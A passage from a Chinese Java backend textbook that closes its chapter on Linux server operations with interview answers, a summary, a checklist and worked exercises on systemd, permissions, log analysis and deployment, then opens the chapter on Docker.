**参考答案：** & 只是让命令在后台执行，终端关闭（SSH 断开）时进程收到 SIGHUP 会退出； `nohup cmd >`

`log 2>&1 &` 忽略 SIGHUP，退出登录后仍运行，但崩溃不会重启、开机不会自启、日志要自己管，只适合临 时使用；systemd 把程序注册为服务，提供指定运行用户、自动重启、开机自启、统一日志（journal）和资 源限制，是生产环境的标准做法；容器化之后这些职责交给 Docker 与编排平台。

**考察点：** 是否知道 SIGHUP 的存在，能否说出生产环境为什么不用 nohup。

**Q7. 软链接和硬链接有什么区别？部署时你会怎么用？**

**参考答案：** 软链接是一个独立的小文件，内容是目标路径，可以跨文件系统、可以指向目录，目标删除后链 接失效；硬链接是同一个 inode 的另一个名字，不能跨文件系统、不能指向目录，删除其中一个名字数据仍 在。部署时常用软链接实现版本切换： `app/minimall.jar` 指向 `releases/` 中的某个版本，发布时 `ln -sfn` 指向新版本，回滚时指回旧版本，systemd 配置不用改。

**考察点：** 对 inode 与路径的理解，能否联系到发布与回滚的实际用法。

**Q8. top 里的 load average、wa 和内存的 available 分别怎么看？**

**参考答案：** load average 是最近 1、5、15 分钟处于运行或等待运行（含不可中断等待）状态的平均进程 数，要和 CPU 核数比较，长期高于核数说明系统忙不过来（结合 `us` / `sy` 与 `wa` 判断是 CPU 还是磁盘）； 三个数从左到右是由近及远，可以看出趋势。 `wa` 是 CPU 等待磁盘 IO 的时间比例，高说明瓶颈在磁盘。内

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

存看 `available` 而不是 `free` ，因为 Linux 会把空闲内存用作缓存，需要时随时释放； `available` 接近 0 而 且没有交换空间时，要警惕 OOM Killer。

**考察点：** 能否读懂系统指标，而不是只会看 %CPU。

### 实践 Practical

**Q9. 说说你是怎么把项目部署到服务器上的。** **参考答案：** 以本章为例：本地 `mvn package` 打出 jar（第 30 章）→ `scp` 上传到服务器 → 部署脚本把 jar 以 时间戳命名保存到 `/opt/minimall/releases/` ， `systemctl stop` ，用 `ln -sfn` 把 `app/minimall.jar` 指向新 版本， `systemctl start` ，循环请求 `/actuator/health` 直到 UP，超时则回滚到上一个版本。服务由 systemd 托管，以专用的 minimall 用户运行，配置与密钥放在 root 才能读的环境文件中，日志同时进 journal 和 `/opt/minimall/logs` 。之后可以演进为 CI/CD 自动执行这个脚本（第 53 章）和容器化部署（第 51 章）。

**考察点：** 是否有完整的链路意识：构建、传输、进程管理、配置与密钥、健康检查、回滚。

**Q10. 用一条命令统计访问日志中访问量最高的 10 个接口。** **参考答案：** 以本章的访问日志格式为例： `awk -F'"' '{print $2}' access.log | awk '{print $1, $2}' |` `sort | uniq -c | sort -rn | head -10` 。第一个 awk 以双引号分隔取出请求行，第二个取方法和路径， `sort | uniq -c` 计数， `sort -rn` 按次数倒序， `head` 取前 10。路径中带 ID 时

（ `/api/products/1` 、 `/api/products/2` ）可以先用 `sed -E 's#/[0-9]+#/{id}#g'` 归一化再统计。如果是 Nginx 默认格式，路径在第 7 列，用 `awk '{print $7}'` 。

**考察点：** 管道组合能力，以及“先看清日志格式再选列”的习惯。

**Q11. systemd 单元文件里你会关注哪些配置？** **参考答案：** `User` / `Group` （不用 root）； `WorkingDirectory` ； `EnvironmentFile` （密钥不写进单元文件）； `ExecStart` 用绝对路径； `SuccessExitStatus=143` （JVM 收到 SIGTERM 后以 143 退出）； `Restart=on-` `failure` 与 `RestartSec` ； `StartLimitIntervalSec` / `StartLimitBurst` 防止无限重启； `TimeoutStopSec` 大于 优雅停机时间； `After` / `Wants=network-online.target` ； `[Install]` 中的 `WantedBy=multi-user.target` 实现 开机自启。进一步可以加 `NoNewPrivileges` 、 `ProtectSystem` 等加固项。修改后要 `daemon-reload` 。 **考察点：** 是否真正写过单元文件，是否理解每一项背后的原因，而不只是复制粘贴。

### 场景 Scenario

**Q12. 线上一台服务器 CPU 100%，你怎么排查？** **参考答案：** 先 `top` 看是哪个进程、 `us` 还是 `sy` / `wa` 高；如果是 java 进程， `top -H -p <PID>` 找到最忙的线 程号， `jstack <PID>` （JDK 21 中 nid 是十进制，可以直接搜索线程号；JDK 17 及更早版本才需要用 `printf` `'%x'` 转成十六进制）找到对应线程，看它停在哪段代码，连续抓两三次确认；同时用 `jstat -gcutil <PID>` `1000` 排除频繁 GC（第 15 章）。常见根因：死循环或低效算法、频繁 Full GC、正则回溯、突发流量。止血 可以先摘流量或重启，但重启前务必保存线程转储，否则现场就没了。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**考察点：** 是否有从进程到线程再到代码的定位链路，以及“先保留现场再止血”的意识。

**Q13. 应用在服务器上启动失败，你会怎么排查？** **参考答案：** 先 `systemctl status` 看退出码（ `203/EXEC` 、 `217/USER` 是 systemd 层面的问题， `1/FAILURE` 要 看应用输出），再 ` journalctl -u  `服务`  -n 100 ` 看完整输出，因为配置文件解析、JVM 启动这类早期错误不 会进日志文件。找 `APPLICATION FAILED TO START` 的说明或最后一个 `Caused by` ，然后对号入座：端口占用 （ `ss -tlnp` 找占用者）、Java 版本（ `UnsupportedClassVersionError` ，核对 class 版本号与 `ExecStart` 中 的 java）、配置错误（缺环境变量、YAML 中的 Tab、profile 没激活）、权限（文件属主、执行权限、低端 口）、内存（ `insufficient memory` 、OOM Killer）、数据库（区分 `Connection refused` 与 `Access` `denied` ）。修复后 `reset-failed` 再启动。

**考察点：** 是否有固定的排查顺序，能否根据关键报错快速分类，而不是盲目重启。

**Q14. 收到告警：磁盘使用率 95%、可用内存很低。你会怎么处理？** **参考答案：** 磁盘： `df -h` 找到满的分区， `du -h --max-depth=1 | sort -h` 逐层定位，常见是日志、堆转 储、旧 jar 和 journal； `du` 与 `df` 对不上时用 `lsof +L1` 找已删除但仍被打开的文件，重启进程或用 ` : >  `文 件 截断； `df -i` 排除 inode 耗尽；之后配置日志滚动和定时清理。内存： `free -h` 看 `available` ， `top` 按 `M` 排序找占用最大的进程， `journalctl -k` 查看是否已经发生 OOM Kill；Java 进程对照 `-Xmx` 与实际 RSS，判断是参数过大还是泄漏（第 15 章用 `jmap` 、堆转储分析）；短期可以加交换空间或扩容，长期调整 参数、拆分同机部署的服务。两类问题都要补上监控告警（第 54 章）。

**考察点：** 资源类问题的系统化排查能力，以及短期止血与长期治理的区分。

### 50.21 本章小结

- **为什么学 Linux**：后端服务最终运行在 Linux 上，Java 后端需要的不是系统管理员的全部技能，而是部 署、查日志、查进程、查端口、管服务、排查启动失败这几件每天都在做的事。学习环境首选 Ubuntu

24.04 LTS，Windows 上用 WSL2，练习目录放在 Linux 自己的文件系统里。

- **文件系统与文件操作**：一棵从 / 开始的目录树，配置在 `/etc` ，日志在 `/var/log` ，自己部署的应用放 `/opt` 。 `rm` 没有回收站，脚本中的删除要防空变量； `cp` 、 `mv` 会静默覆盖；符号链接是发布与回滚的基 础。
- **查看与搜索**：小文件 `cat` ，大文件 `less` ，盯日志 `tail -F` ； `grep -n/-A/-E/-o/-r` 找内容， `find -` `name/-mtime/-size` 找文件；管道把小工具串成流水线， `> file 2>&1` 的顺序不能反； `awk` 按列统计， `sort | uniq -c | sort -rn` 是计数套路，ISO 时间字符串可以直接比较大小。
- **权限**：r、w、x 对文件和目录含义不同，删除文件看的是目录的 w；数字写法 755、644、600 要能脱口 而出；应用必须以专用的普通用户运行，这是最小权限原则。
- **进程**： `ps` 、 `pgrep` 、 `jps` 找进程， `top -H` 配合 `jstack` 查 CPU； `kill -15` 让 Spring Boot 优雅停 机， `kill -9` 是最后手段； `nohup` 只用于临时验证。
- **网络**： `ss -tlnp` 看谁在监听、监听在哪个地址， `curl` 在服务器本机验证应用， `nc -zv` 验证端口，防火 墙与安全组是两道门；“拒绝看进程与端口，超时看防火墙与路由”。
- **systemd**：单元文件指定运行用户、工作目录、环境文件、绝对路径的启动命令、自动重启与开机自启， `systemctl` 管理， `journalctl` 查看； `SuccessExitStatus=143` 与 `TimeoutStopSec` 让 Java 应用正常停

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

机；改完单元文件要 `daemon-reload` 。

- **远程与自动化**：SSH 密钥登录（目录 700、私钥 600）， `~/.ssh/config` 起别名， `scp` / `rsync` 传文件； 部署脚本要 `set -euo pipefail` 、变量加引号、健康检查看内容、失败自动回滚；cron 任务用绝对路径并 记录输出，先手动跑一遍。
- **排查启动失败**：先 `systemctl status` 看退出码，再 `journalctl -u` 看完整输出（很多早期错误不在日志 文件里），找 `APPLICATION FAILED TO START` 或最后一个 `Caused by` ，按端口、Java 版本、配置、权 限、内存、数据库六类对号入座。

**知识连接** **本章之后**

- 第 51 章：Docker 镜像就是一个精简的 Linux， `docker exec` 进容器后用的仍是本章命令；容器退 出码 137、143 与本章的信号一一对应。
- 第 52 章：在本章 systemd 托管的基础上加 Nginx 反向代理、HTTPS、SSH 加固（禁用密码登录） 与上线检查清单。
- 第 53 章：CI/CD 流水线通过 SSH 执行本章的部署脚本，部署密钥的管理沿用本章的做法。
- 第 54 章：用 Actuator 与监控系统替代“登录服务器看一眼”，磁盘、内存、错误率告警是本章各 类故障的预警。
- 第 59 章：线上性能与故障排查会反复用到 `top -H` 、 `ss` 、 `df` 、 `free` 、 `journalctl` 与第 15 章的 JVM 诊断工具。

### 50.22 掌握检查清单（Mastery Checklist）

我能在 Windows 上安装 WSL2 并确认 systemd 已启用，能说出 `/mnt/c` 和 Linux 文件系统的区别。

我能不查资料完成目录创建、复制、移动、删除和符号链接切换，并知道哪些操作会静默覆盖或无法恢 复。

我能用 `tail -F` 、 `grep -A` 、 `less` 在几分钟内从日志中找到一次报错的堆栈和对应的代码行。

我能用 `awk` 、 `sort` 、 `uniq` 从访问日志统计状态码分布、访问最多的接口、平均耗时和每分钟错误数。

我能读懂任意一行 `ls -l` ，说出谁能读、写、执行或删除这个文件，并用 `chmod` 、 `chown` 修正它。

我能创建不能登录的系统用户，并解释为什么应用不能用 root 运行。

我能找出某个端口被哪个进程占用，判断它监听的地址，并决定停掉它还是更换端口。

我能解释 `kill -15` 与 `kill -9` 对 Spring Boot 的不同影响，以及退出码 143、137 的由来。

我能从零写出 MiniMall 的 systemd 单元文件和环境文件，并逐行解释每个配置项存在的理由。

我能用 `systemctl` 与 `journalctl` 完成启停、开机自启、按时间范围查看日志，并验证自动重启生效。

我能配置 SSH 密钥登录与 `~/.ssh/config` ，排查 `Permission denied (publickey)` 。

我能写出带 `set -euo pipefail` 、健康检查与回滚的部署脚本，以及一个经过手动测试的 cron 任务。

面对启动失败，我能根据退出码和关键报错，在端口、Java 版本、配置、权限、内存、数据库六类原因 中快速定位。

我能处理磁盘满（含“已删除但仍被打开的文件”）与 OOM Killer 两类资源问题。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 50.23 练习答案与解析

**练习 50-1 解答**　依次为： `/opt/minimall` （ `..` 是上一级）； `/opt/minimall/releases` （ . 是当前目录 `/opt/minimall` ，进入 `app` 后 `..` 又回到 `/opt/minimall` ，再进入 `releases` ）； `/home/deploy` （ ~ 是当前 用户的家目录）； `/opt/minimall/releases` （ `cd -` 回到上一次所在的目录，并会把它打印出 来）； `/var/log` （ `/tmp/..` 就是 / ）。Shell 是按路径的每一段依次解析的， . 和 `..` 可以出现在路径的任 何位置。

**练习 50-2 解答**　deploy 不是属主，但在 minimall 组中，所以文件权限只看中间三位 `r--` ：(1) 能读；(2) 不能修改，组没有 w。(3) **能删除**：删除是修改目录的内容，看的是目录的权限，目录对组是 `rwx` ，有 w 和 x 就能删除其中的任何文件（目录没有设置粘滞位）。(4) 能新建，同样因为目录对组有 w 和 x。这道题说明： 日志目录的写权限给了谁，谁就能删除所有日志，所以 `logs` 目录应当只有 minimall 用户可写（ `drwxr-x--` - ）。

**练习 50-3 解答**　`kill -15` 发送 SIGTERM，JVM 捕获后执行关闭钩子，Spring Boot 停止接收新请求、等 待进行中的请求完成（默认最多 30 秒）、关闭连接池、刷出日志，然后以 `128 + 15 = 143` 退出。 `kill -9` 发送 SIGKILL，进程无法捕获，内核立即终止它，什么清理都来不及做。因为 JVM 是以“退出码 143”而不 是“被信号杀死”的方式结束的，systemd 默认会把它当成失败， `systemctl stop` 之后服务显示为 failed， 用 `kill PID` 手动停止的进程还会被 `Restart=on-failure` 重新拉起来（ `systemctl stop` 发起的停止本身不 会触发重启）； `SuccessExitStatus=143` 告诉 systemd 这是正常退出。退出码 137 是 `128 + 9` ，表示进程被 SIGKILL 杀死，在容器平台上最常见的原因是超出内存限制被 OOM Killer 杀死，或者优雅停止超时后被强制 杀死（第 51 章）。

**练习 50-4 解答**　`127.0.0.1:8080` 只在回环地址上监听，只有本机能连接； `*:8080` 在所有网卡上监听，外 部也能连接。“本机正常、外部不行”的常见原因：1. 应用监听在 127.0.0.1（配置了 `server.address` ）；2. 系统防火墙（ufw/firewalld）没有放行 8080；3. 云平台安全组没有放行；4. 访问的地址不对，例如用了服 务器的内网 IP、或 DNS 指向了别的机器；5. 应用在 WSL2 中，局域网里的其他电脑访问不到 WSL2 的 NAT 地址。按 50.11.5 节的流程从里到外逐层排除。

**练习 50-5 解答**　`start` 立即启动服务，但不影响开机行为； `enable` 在 `multi-user.target` 下建立链接， 让服务开机自启，本身不启动服务，两者常合写为 `enable --now` 。修改了单元文件（或在 `.service.d/` 中添 加了覆盖片段）之后必须 `daemon-reload` ，否则 systemd 继续使用缓存的旧配置； `systemctl edit` 会自动 重新加载。 `Type=simple` 时，systemd 在进程创建之后就认为启动完成， `start` 立即返回，而 Spring Boot 还需要几秒到几十秒初始化，期间还可能因为数据库连不上等原因失败退出，所以必须用健康检查确认应用真 正可用。

**练习 50-6 解答**　运行结果（笔者把题目中的 6 行保存为 `access.log` 后执行）：

第一条只保留状态码 ≥ 400 的 4 行，取第 7 列（状态码），排序后计数：500 出现 2 次，409、404 各 1 次。 `sort -rn` 按数字倒序，两个 1 次数相同时再比较整行内容，倒序下 `409` 排在 `404` 前面。第二条筛出第

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

9 列耗时大于 30 毫秒的两行，打印路径和耗时；注意 `$5` 是路径，因为时间 `[02/Nov/2026:01:30:01 +0000]` 中间有空格，占了第 2、3 两列。

**练习 50-7 解答**　问题一： `/etc/minimall/minimall.env` 是 644，服务器上任何用户都能读到数据库密码和 JWT 密钥，修复为 `sudo chown root:root /etc/minimall/minimall.env && sudo chmod 600` `/etc/minimall/minimall.env` （systemd 以 root 读取它，应用不需要读权限）。问题二：私钥 `id_ed25519` 是 644，其他用户可以拷走，ssh 也会因为权限过宽拒绝使用它，修复为 `chmod 600 ~/.ssh/id_ed25519` ；它 已经暴露过，稳妥的做法是生成新密钥并在服务器上替换公钥。 `deploy.sh` 属于 root、750，只有 root 能修 改、通过 sudo 执行，是合理的； `logs` 目录 750 属于 minimall 也是正确的。

**练习 50-8 解答**　至少有以下问题：1. `User=root` ：违反最小权限原则，应用被攻破即整机失守，并会留下 root 属主的日志文件。2. `WorkingDirectory=/home/deploy` ：应用依赖某个人的家目录，账号被删除服务就起 不来；应改为 `/opt/minimall` 。3. `ExecStart` 中的 `java` 没有写绝对路径， `minimall.jar` 也是相对路径： java 不在 systemd 的固定搜索路径中时会报 `203/EXEC` ，jar 的位置也随工作目录变化，应写 `/usr/bin/java` `... -jar /opt/minimall/app/minimall.jar` 。4. 密码写在 `Environment=` 中：单元文件通常人人可读， `systemctl show minimall -p Environment` 也能看到，应改用权限 600 的 `EnvironmentFile` 。5. `Restart=always` 且没有 `RestartSec` ：正常退出也会被重启，默认间隔只有 100 毫秒，配置错误时会迅速刷 满日志并撞上启动次数限制；应改为 `Restart=on-failure` 加 `RestartSec=5` 。6. 缺少

`SuccessExitStatus=143` ，每次停止后显示 failed。7. 缺少 `[Unit]` 段的 `Description` 与 `After=network-` `online.target` 。8. 缺少 `[Install]` 段， `systemctl enable` 会提示这个单元没有安装配置、无法设置开机自 启。另外 profile 写在命令行里也不如放进环境文件统一管理， `-Xmx` 也应与 `-Xms` 、时区等参数一起放进 `JAVA_OPTS` 。正确写法见 50.17.5 节。

**练习 50-9 解答**　Shell 从左到右处理重定向： `2>&1` 先让 stderr 指向 stdout **当时**的去向（终端），然后 \> `console.log` 才把 stdout 改到文件，所以标准输出进了 `console.log` ，标准错误留在了原来的地方。笔者在 stderr 不是终端的环境中验证，运行结果（第一行是留在屏幕上的 stderr）：

```
to stderr
[console.log]
to stdout
```

在交互式终端里情况稍有不同：GNU nohup 发现 stderr 是终端时，会把它也重定向到标准输出，所以这条 命令“碰巧”也能把错误写进文件；但在脚本、CI、SSH 远程执行等 stderr 不是终端的环境中，JVM 启动失 败的原因（写在 stderr 上的 `UnsupportedClassVersionError` 、 `Unable to access jarfile` 等）就不会出现 在 `console.log` 里。哪条信息走哪个通道并不好猜：笔者实测，内存不足时 `# There is insufficient` `memory ...` 那段报告写在 stdout 上，它前面的 `os::commit_memory ... failed` 警告却写在 stderr 上。所 以不要赌，正确写法是 `nohup java -jar app/minimall.jar > console.log 2>&1 &` ，这样在任何环境中两者 都进文件。

**练习 50-10 解答**　运行结果（针对 `sample-logs/access_log.2026-11-02.log` ）：

**Shell**

```
awk '{gsub(/"/, "", $4); print $9, $4, $5}' access_log.2026-11-02.log | sort -rn | head -3awk '{print substr($2, 14, 5)}' access_log.2026-11-02.log | uniq -c
```

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

 19 01:27 16 01:28

第一条把耗时放在第一列， sort -rn 按数值倒序后取前 3； gsub(/"/, "", $4) 去掉方法前面的双引号。最 慢的两个请求都是应用启动后的第一批请求：第一次健康检查和第一次下单要初始化连接、加载类、等待 JIT 编译，这就是“预热”，评估接口性能时应排除。第二条用 substr 截取“时:分”，日志本身按时间有序， 相同的分钟天然相邻，所以这里可以省略 sort 直接 uniq -c 。

### 练习 50-11 解答　参考实现：

**/opt/minimall/bin/clean-logs.sh** **Shell**

#!/usr/bin/env bash _# 删除 14 天前的滚动日志和 7 天前的堆转储；由 cron 每天执行_

set -euo pipefail

LOG\_DIR=${LOG\_DIR:-/opt/minimall/logs} \[\[ -d "$LOG\_DIR" \]\] \|\| { echo "目录不存在：$LOG\_DIR" \>&2; exit 1; }

echo "\[$(date '+%F %T')\] clean start: $LOG\_DIR" find "$LOG\_DIR" -type f -name "\*.gz" -mtime +14 -print -delete

find "$LOG\_DIR" -type f -name "\*.hprof" -mtime +7 -print -delete

### 笔者在 50.7.2 节的练习目录中补充了一个 20 天前的 .gz 和一个 9 天前的 .hprof ，运行结果（目录不存在 时脚本输出 目录不存在：nosuch 并以 1 退出）：

\[2026-11-02 10:03:00\] clean start: logs logs/minimall.log.2026-10-13.0.gz

logs/java\_pid1111.hprof

用 sudo crontab -u minimall -e 添加： 15 3 \* \* \* /opt/minimall/bin/clean-logs.sh \>\> /opt/minimall/logs/clean.log 2\>&1 。要点： -type f 避免误删目录； -print 在前留下删除记录；目录检 查防止 LOG\_DIR 写错时在意外的位置执行；JVM 默认把堆转储写到工作目录，而 /opt/minimall 属于 root、应用写不进去，所以要用 -XX:HeapDumpPath=/opt/minimall/logs 把它指到日志目录，这样既能成功生 成，也能被这个脚本清理。

### 练习 50-12 解答　参考实现：

**Shell**

wait\_for\_health() { local url=$1 timeout=$2 body

 local deadline=$((SECONDS + timeout)) _# SECONDS 是 bash 内置的“已运行秒数”_ while (( SECONDS \< deadline )); do

 body=$(curl -fsS --max-time 1 "$url" 2\>/dev/null \|\| true) if \[\[ "$body" == \*'"status":"UP"'\* \]\]; then

 return 0 fi

 sleep 1 done

 return 1 }

if wait\_for\_health "http://127.0.0.1:8080/actuator/health" 60; then

| echo | "healthy after  |  | ${SECONDS}s" |
| --- | --- | --- | --- |
| else |  |  |  |
| echo | "not healthy after  |  | ${SECONDS}s" \>&2 |

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作 `exit 1`

```
fi
```

笔者分别对一个刚启动的应用和一个没有监听的端口（超时设为 3 秒）调用，运行结果依次为 `healthy after` `7s` 与 `not healthy after 3s` 。用 `SECONDS` 计算截止时间，比“循环 N 次”更准确，因为每次 curl 本身也 要花时间； `local` 让变量不污染脚本的其他部分； `|| true` 防止 curl 失败时被 `set -e` 直接终止脚本；用函 数的返回值（0 成功、1 失败）而不是打印文字来表达结果，调用方才能用 `if` 判断。

**练习 50-13 解答**　**根本原因**：脚本是 Windows 换行符（CRLF），第一行实际是 `#!/usr/bin/env bash\r` ， 系统要找的程序名是 `bash\r` ，自然不存在。 `file` 的输出中 `with CRLF line terminators` 就是证据， `cat -` `A deploy.sh` 能看到每行末尾的 `^M$` 。如果用 `bash deploy.sh` 执行，则会出现 `$'\r': command not found` 之类的错误。**修复**： `sed -i 's/\r$//' deploy.sh` （或 `sudo apt install dos2unix` 后 `dos2unix` `deploy.sh` ），笔者实测修复后 `file` 的输出变为 `Bourne-Again shell script, Unicode text, UTF-8 text` `executable` （脚本里有中文注释，所以是 UTF-8 文本）。**预防**：编辑器把换行符设为 LF（VS Code 右下角 可切换）；在仓库中加入 `.gitattributes` ，写一行 `*.sh text eol=lf` ，避免 Windows 上的 Git 在检出时 把脚本转成 CRLF。

**练习 50-14 解答**　`status=203/EXEC` 说明 systemd 无法执行 `ExecStart` 中的程序。 `ls /opt` 显示 JDK 实 际解压在 `/opt/jdk-21.0.12.1+1` ，而单元文件写的是 `/opt/jdk-21` ，路径不存在； `journalctl -u minimall` 中会有 `Failed at step EXEC spawning /opt/jdk-21/bin/java: No such file or directory` 。推荐的修复是 建一个稳定的符号链接，以后升级 JDK 只需要切换链接，不用改单元文件：

**Shell**

`sudo` `ln -sfn /opt/jdk-21.0.12.1+1 /opt/jdk-21` ` sudo -u minimall /opt/jdk-21/bin/java -version     `_# 以服务用户的身份验证能否执行_

```
sudo systemctl reset-failed minimall && sudo systemctl restart minimall
```

如果选择直接修改 `ExecStart` 中的路径，记得先 `daemon-reload` 。另外要确认解压出的目录对 minimall 用 户可读、 `bin/java` 可执行（压缩包一般是 755）。

**练习 50-15 解答**　原因一：应用只监听在回环地址。 `[::ffff:127.0.0.1]:8080` 是 127.0.0.1 在 IPv6 套接字 上的“IPv4 映射地址”写法，来源是配置文件中的 `server.address: 127.0.0.1` ，外部的连接根本到不了应 用。原因二：ufw 已启用，规则里只有 OpenSSH，发往 8080 的数据包被直接丢弃，这也是笔记本端表现为 **超时**而不是“拒绝”的原因。修复：删除 `server.address` （或改为 `0.0.0.0` ）后重启服务； `sudo ufw allow` ` from  `你的`IP to any port 8080 proto tcp` ；同时检查云安全组。不过要注意：如果计划用 Nginx 反向代理 （第 52 章），**应用只监听 127.0.0.1 正是推荐做法**，此时应该放行的是 80/443，而不是 8080。 **练习 50-16 解答**　`lsof +L1` 列出“链接数小于 1”的打开文件，也就是已经被删除、但仍被进程打开的文 件：java 进程（PID 4321）通过 12 号文件描述符仍在写 `minimall.log.huge` ，链接数为 0，标记为 `(deleted)` 。Linux 中 `rm` 删除的只是目录里的文件名，只要还有进程持有这个文件，数据块就不会释放，所 以 `du` （统计目录中能看到的文件）只有 212 MB，而 `df` （统计文件系统实际占用）仍是 100%。修复： `sudo systemctl restart minimall` 让进程关闭文件；不能马上重启时，可以通过进程的文件描述符把它截 断： `sudo truncate -s 0 /proc/4321/fd/12` ，空间立即释放。预防：清空正在写入的日志用 ` : >  `文件 或 `truncate -s 0` ，不要 `rm` ；依靠日志滚动与 `total-size-cap` 限制总量。

**练习 50-17 解答**　复现统计使用 50.7 节的命令，结果应为：ERROR 3 条、WARN 与 ERROR 共 12 条；错 误码 `INSUFFICIENT_STOCK` 3 次、 `PRODUCT_NOT_FOUND` 2 次、 `PRODUCT_OFF_SALE` 1 次；状态码 200 共 19

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

次、201 共 5 次、409 共 4 次、500 共 3 次、404 与 400 各 2 次；35 个请求平均 28.3 ms；5xx 在 01:27 出现 1 次、01:28 出现 2 次。修复空指针时只改 `toResponse` 中计算摘要的那一行，关键代码：

**Java**

```
String summary = description == null ? ""
        : description.length() > 12 ? description.substring(0, 12) + "..." : description;
```

重新 `mvn package` 后用部署脚本发布， `curl -s localhost:8080/api/products/4` 返回 200， `summary` 为空 字符串。顺手把这次修复补进单元测试（第 48 章），防止回归；也可以思考一下，摘要逻辑是否应该放到 DTO 的转换方法里统一处理。

**练习 50-18 解答**　手册没有标准答案，但至少应包含：1. 服务概况：服务名 `minimall` 、运行用户、端口、 依赖的 MySQL 地址；2. 位置： `/opt/minimall` 的目录结构、单元文件与环境文件的路径（只写路径，**不写** **密钥内容**）；3. 日常操作： `systemctl start/stop/restart/status minimall` 、 `journalctl -u minimall -` `f` 、 `tail -F /opt/minimall/logs/minimall.log` ；4. 发布与回滚： `sudo /opt/minimall/bin/deploy.sh` `<jar>` ，以及手动回滚的三条命令（ `ln -sfn` 指回旧版本、 `restart` 、检查 health）；5. 故障速查：50.17.6 节末尾的六类故障表。让同学“只看手册操作”的目的是检验它是否自洽：卡住的地方，往往是你脑子里默认 知道、却没有写下来的前提（例如“要先 sudo”“要先 daemon-reload”），把这些补上，手册才真正可 用。

## Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

**PHASE 8 · DEVOPS & DEPLOYMENT · 运维与部署**

**第 51 章**

# Docker 与 Docker Compose

_Chapter 51 · Docker & Docker Compose_

**本章学习目标**

- 解释 Docker 解决了什么问题，比较容器与虚拟机，并画出 Docker 的架构（Client、Daemon、 Image、Container、Registry）。
- 使用 `docker` 命令完成镜像与容器的日常操作：拉取、运行、查看日志、进入容器、检查状态、清 理。
- 正确配置端口映射、数据卷与自定义网络，解释“容器里的 localhost 不是宿主机”与“容器名就是 主机名”。
- 编写 Spring Boot 多阶段 Dockerfile，逐行说明依赖缓存、非 root 用户、 -

`XX:MaxRAMPercentage` 、时区与编码的作用。

- 构建镜像、打标签，并推送到 Docker Hub、GHCR 或阿里云 ACR。
- 编写 `compose.yaml` ，用健康检查控制启动顺序，一条命令运行 Spring Boot + MySQL + Redis +

RabbitMQ。

- 用 `logs` 、 `exec` 、 `inspect` 与退出码（0、1、137、143）排查容器启动失败、连接失败和内存超 限。
- 说出 Kubernetes 中 Pod、Deployment、Service 分别解决什么问题（进阶）。

**知识连接** **本章在路线图中的位置**

- **前置知识**：第 2 章（localhost、端口与 `0.0.0.0` ）；第 13 章（时间统一用 UTC）；第 15 章 （JVM 内存与 `MaxRAMPercentage` ）；第 20、44 章（已经照着 `docker run` 启动过 MySQL 和 Redis）；第 30 章（fat jar、外部化配置、环境变量命名规则）；第 50 章（Linux 命令、进程与信 号、文件权限）。
- **本章解决的问题**：把“应用 + 运行环境 + 依赖的中间件”变成可重复、可移植的标准单元，让任何 人都能用一条命令得到和你一模一样的环境。
- **后续应用**：第 52 章把进程管理从 systemd 演进到容器；第 53 章在 GitHub Actions 中构建镜像并 推送到 GHCR；第 54 章用 Compose 启动 Prometheus 与 Grafana；第 58 章的服务注册与发现 要解决容器 IP 不固定的问题，扩展挑战中用 Compose 编排全部微服务；第 65 章为 LearnHub 编 写完整的 Dockerfile 与 compose.yaml。

Java 后端开发完整自学教材 · 第四卷 第 51 章 Docker 与 Docker Compose

### 51.1 为什么需要 Docker MUST KNOW

### 51.1.1 “在我电脑上能跑”

设想 MiniMall 团队来了一位新同事。按照项目文档，他要先安装 JDK 21、Maven 3.9、MySQL 8.4、Redis 7.4、RabbitMQ 4.1，再逐个改配置、建库、导入数据。一天过去，他遇到了这些问题：

- 他的电脑上几年前装过 MySQL 5.7，服务器默认字符集是 latin1，中文商品名存进去变成了问号。
- Redis 官方不提供 Windows 版本，他装了一个第三方移植版，版本停留在 5.0。
- RabbitMQ 依赖 Erlang，Erlang 的版本又和 RabbitMQ 的版本有对应关系。
- 测试服务器上的 JDK 是 17，你用了 Java 21 的新语法，部署后启动失败。

这就是著名的“**在我电脑上能跑（It works on my machine）**”问题：代码相同，**运行环境**却各不相同 ——操作系统、JDK 版本、中间件版本、配置文件、时区、字符集，任何一项不同都可能让程序出错。环境 越多（开发、测试、预发、生产），出问题的组合就越多。

**通俗理解** **集装箱**

在集装箱出现之前，货物有大有小、有软有硬，每到一个港口都要重新搬运、重新捆扎。集装箱把货物 装进**统一规格的箱子**，轮船、火车、卡车都只认箱子，不关心里面装的是什么。

Docker 做的是同一件事：把应用和它需要的一切（JRE、依赖、配置、系统库）装进一个标准的“箱 子”——**镜像**，任何装了 Docker 的机器都能用同样的方式运行它。类比到此为止，下面回到准确的技 术定义。

### 51.1.2 Docker 是什么

**Docker** 是一个用来构建、分发和运行**容器（Container）**的平台。容器是一个被隔离起来的普通进程：它有

自己独立的文件系统、网络和进程视图，看起来像一台单独的小机器，实际上直接运行在宿主机的操作系统内 核上。创建容器的模板叫**镜像（Image）**，镜像里打包了应用运行所需的全部文件。

有了 Docker，前面那位新同事只需要安装 Docker，然后在项目目录执行一条命令（本章 51.13 节的成 果）：

**Shell**

```
docker compose up -d
```

几分钟后，版本完全一致的 MySQL、Redis、RabbitMQ 和 MiniMall 应用就全部运行起来了，数据库表和 种子数据也已自动导入。归纳起来，Docker 解决了四个问题：

| **问题** | **没有 Docker 时** | **有了 Docker 之后** |
| --- | --- | --- |
| 环境一致性 | 每台机器手工安装，版本和配置各不相同 | 同一个镜像在开发、测试、生产运行，环境随镜像走 |
| 隔离 | 两个项目需要不同版本的 MySQL，只能装在同一台机器上互相干扰 | 每个容器有自己的文件系统和端口空间，互不影响 |
| 快速交付 | 部署要写长长的安装文档，手工执行 | 交付物就是镜像， `docker run` 即可启动 |
| 扩容 | 新服务器要从头装环境 | 拉取镜像、启动容器，几秒到几十秒 |

